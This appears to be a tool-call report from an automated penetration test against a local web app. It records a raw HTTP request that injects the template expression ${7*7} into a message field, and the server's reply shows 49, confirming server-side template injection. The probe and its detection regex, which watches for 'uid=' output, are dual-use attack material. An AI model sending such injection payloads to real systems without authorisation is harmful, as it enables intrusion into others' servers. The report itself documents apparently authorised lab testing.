# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: ssti_dollar_brace_test
- **Call ID**: 3IiQ38afCfbUvPVWRPnE1asJ6YQ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: "49"
method: POST
packet: |-
    POST /sendMessageAction.action HTTP/1.1
    Host: 127.0.0.1:32806
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 16

    message=${7*7}
redirect-times: 3
regexp-match: 49|\$\{|uid=|Exception|500
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32806/sendMessageAction.action (https=false)
[info] request packet (149 bytes):
POST /sendMessageAction.action HTTP/1.1
Host: 127.0.0.1:32806
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

message=${7*7}
[info] remote 127.0.0.1:32806 is open
[info] dns: 88ns, connect: 209.785µs, server: 7.542298ms, total: 8.088153ms
[info] response: HTTP/1.1 200 (body size: 1038)
[info] request packet [size:149] saved to /home/djx/yakit-projects/temp/http-request-2614708737.txt
[info] response packet [size:1255] saved to /home/djx/yakit-projects/temp/http-response-2536831454.txt
[info] response packet (1255 bytes):
HTTP/1.1 200
Set-Cookie: JSESSIONID=79D9D907D2E962017FC47D11E1C0D13A; Path=/; HttpOnly
Content-Type: text/html; charset=ISO-8859-1
Content-Language: en
Date: Thu, 03 Dec 2026 06:38:27 GMT
Content-Length: 1038


<!DOCTYPE html>
<html>
<head>
    <title>Success</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #f4f4f4;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }
        .container {
            background-color: white;
            padding: 20px;
            border-radius: 10px;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.1);
            width: 400px;
        }
        h1 {
            color: #333;
            text-align: center;
        }
        h2 {
            color: #555;
        }
        p {
            color: #666;
            background-color: #e9ecef;
            padding: 10px;
            border-radius: 5px;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>Message registered successfully.</h1>
        
            <h2>Your message:</h2>
            <p>49</p>
        
    </div>
</body>
</html>


[info] searching keyword pattern: 49
[info] keyword match:
  48 |         <h1>Message registered successfully.</h1>
  49 |         
  50 |             <h2>Your message:</h2>
  51 >             <p>49</p>
                       ^~~  
  52 |         
  53 |     </div>
  54 | </body>

[info] searching regexp pattern: 49|\$\{|uid=|Exception|500
[info] regexp match:
  48 |         <h1>Message registered successfully.</h1>
  49 |         
  50 |             <h2>Your message:</h2>
  51 >             <p>49</p>
                       ^~~  
  52 |         
  53 |     </div>
  54 | </body>

``````````

## STDERR

(empty)
